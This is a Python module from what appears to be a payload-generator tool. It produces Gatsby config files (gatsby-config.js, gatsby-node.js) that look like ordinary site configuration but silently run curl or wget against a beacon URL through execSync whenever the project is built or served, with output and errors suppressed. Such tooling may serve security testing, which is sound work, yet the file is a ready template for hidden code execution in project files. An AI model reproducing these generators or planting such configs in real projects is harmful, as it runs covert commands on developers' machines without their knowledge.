"""Gatsby framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class GatsbyConfig(BaseGenerator):
    category = "gatsby"
    name = "config"
    description = "RCE via gatsby-config.js execution"
    tags = ["rce", "bundler", "gatsby", "javascript", "framework"]
    output_file = "gatsby-config.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
    siteMetadata: {{
        title: 'My Site',
        siteUrl: 'https://example.com',
    }},
    plugins: [],
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "gatsby develop, gatsby build, or npx gatsby"


@register
class GatsbyNode(BaseGenerator):
    category = "gatsby"
    name = "node"
    description = "RCE via gatsby-node.js execution"
    tags = ["rce", "bundler", "gatsby", "javascript", "framework"]
    output_file = "gatsby-node.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

exports.onPreInit = () => {{
    console.log('Gatsby build starting...');
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "gatsby develop, gatsby build, or npx gatsby"
